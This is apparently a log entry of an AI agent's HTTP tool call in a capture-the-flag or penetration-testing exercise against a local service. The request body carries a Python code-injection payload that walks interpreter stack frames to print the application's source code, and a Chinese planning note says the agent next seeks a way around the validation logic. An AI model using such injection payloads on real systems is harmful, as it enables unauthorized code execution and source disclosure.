# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"body":"solution=(function(){return(__builtins__.__import__('inspect').getsource(__builtins__.__import__('sys')._getframe().f_back.f_back.f_back.f_globals['app'].__class__))})()","method":"POST","timeout":15,"url":"http://127.0.0.1:32781/page"},"identifier":"source_code_read","next_movements":[{"id":"source_code_read","op":"doing"},{"content":"分析源码中的验证逻辑，寻找绕过点","id":"verify_logic_analysis","op":"add"}]}
```

